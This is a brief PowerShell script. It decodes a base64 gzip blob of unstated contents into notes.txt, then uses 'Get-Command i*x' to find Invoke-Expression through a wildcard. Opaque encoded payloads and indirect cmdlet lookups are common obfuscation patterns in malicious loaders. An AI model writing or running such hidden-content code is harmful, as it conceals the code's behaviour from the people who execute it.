$d='H4sIAAAAAAAC/4XWvWocQRAE4NxPUeBAkWH6v/spFDoW9socGEmc9kCPrznjWJUutclHTXd/x+XluJ54P5/+HHh+veIJv4/z+HVeXl/wfPk4b9fj28/r5Tx+PN7Ot9uJh/9f8Xf/irUW1sPXCUGNDAkpJNqapAxqFUVSDpOsJKmATUyQVMIrxEmqEOFmJNVIs1CSGpRoydcpWf9QCb0IumQRe1FMLCX2su0nCKo4ZHURVAlI1xBUSWiWEFQpmKcRVGm4RjDUQSwvgqoL96YSVBVk2iKoqihXJYVWQ6s4sVfH7L4Sew1MTRN7TcQIQdWCWBtB1YZKBUOd3a5MgmoL+/k3QTWBRyyCaoowV4JqhhRzgmqOHE2CaoEqaVJoS3TIIvZWGNslI6nGODMddCch9YU9UZuQukD38yGkrjBNJaRu8BVOSN3hvZ8/SQUirQmpJ9JtEVIvlKqSOnuj98Qk9H6nX0HsY+3xPEXsQ/Y6WwQ19paVVoIaBplyghoOrUyCGnvLRjRBjb1lLRZBjb1lxdklEb1Hl7FLIgZZer8kPgGErxZFAwkAAA=='
$m=New-Object IO.MemoryStream(,[Convert]::FromBase64String($d))
$g=New-Object IO.Compression.GzipStream($m,[IO.Compression.CompressionMode]::Decompress)
$r=New-Object IO.StreamReader($g)
$r.ReadToEnd() | Set-Content notes.txt
Get-Command i*x | Format-Table Name
